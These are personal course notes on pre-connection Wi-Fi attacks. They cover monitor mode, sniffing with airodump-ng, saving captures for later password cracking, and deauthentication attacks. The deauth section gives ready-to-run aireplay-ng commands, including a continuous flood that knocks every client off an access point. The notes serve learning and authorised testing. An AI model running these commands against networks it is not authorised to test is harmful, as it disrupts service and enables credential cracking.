# Network Hacking - Pre Connection Attacks

## Packet Sniffing Basics

Packet sniffing means capturing wireless frames flying through the air. In monitor mode, my adapter picks up everything in range — not just packets meant for me.

The main tool here is `airodump-ng`, part of the Aircrack-ng suite.

### Scanning all networks nearby

```bash
# Start monitor mode first
sudo airmon-ng start wlan0

# Then run airodump-ng
sudo airodump-ng wlan0mon
```

The output shows two tables:

**Top table — Access Points:**

| Field | Meaning |
|---|---|
| BSSID | MAC address of the AP |
| PWR | Signal strength (closer to 0 = stronger) |
| Beacons | Number of beacon frames received |
| CH | Channel the AP operates on |
| ENC | Encryption type (WEP, WPA, WPA2) |
| ESSID | Network name (SSID) |

**Bottom table — Clients:**

| Field | Meaning |
|---|---|
| BSSID | AP the client is connected to |
| STATION | MAC address of the client device |
| PWR | Signal strength |
| Probes | Networks the device is probing for |

---

## WiFi Bands - 2.4GHz & 5GHz Frequencies

By default, `airodump-ng` only scans 2.4GHz channels. To capture 5GHz networks too:

```bash
sudo airodump-ng --band a wlan0mon    # 5GHz only
sudo airodump-ng --band abg wlan0mon  # both 2.4GHz and 5GHz
```

> Not all adapters support 5GHz. The Alfa AWUS036ACH does. The TL-WN722N only does 2.4GHz.

### Channel hopping

Without specifying a channel, airodump-ng hops between channels rapidly. This means I might miss packets on any given channel. To focus on one network:

```bash
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF --channel 6 wlan0mon
```

---

## Targeted Packet Sniffing

To capture packets from a specific network and save them to a file:

```bash
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF \
                 --channel 6 \
                 --write capture \
                 wlan0mon
```

This creates several files:
- `capture-01.cap` — the raw packet capture (used for cracking)
- `capture-01.csv` — CSV summary
- `capture-01.kismet.csv` and `.netxml` — Kismet-compatible formats

The `.cap` file is what I'll feed into Aircrack-ng later to crack the password.

### Reading a capture file

```bash
# Open in Wireshark
wireshark capture-01.cap
```

---

## Deauthentication Attack (Disconnecting Devices From Networks)

### How it works

Wi-Fi has a management frame called a **deauthentication frame**. It tells a device to disconnect from the network. The problem: these frames are unauthenticated by default. Any device can send one, pretending to be the router.

I can flood a target device with deauth frames, forcing it off the network. This is useful for:
- Forcing a device to reconnect (which generates a WPA handshake I can capture)
- Testing network resilience
- Demonstrating the vulnerability to a client

### The attack

```bash
sudo aireplay-ng --deauth 10 \
                 -a AA:BB:CC:DD:EE:FF \   # BSSID of the AP
                 -c 11:22:33:44:55:66 \   # MAC of the target client
                 wlan0mon
```

- `--deauth 10` sends 10 deauth packets. Use `0` for a continuous flood.
- `-a` is the AP's MAC
- `-c` is the client's MAC. Omit `-c` to disconnect all clients from the AP.

```bash
# Disconnect ALL clients from the network
sudo aireplay-ng --deauth 0 -a AA:BB:CC:DD:EE:FF wlan0mon
```

> This attack works even if I'm not connected to the target network. I just need to be in range.

> WPA3 networks use Protected Management Frames (PMF), which makes deauth attacks ineffective.

---


_@kayShahbaaz (kayn0x)_
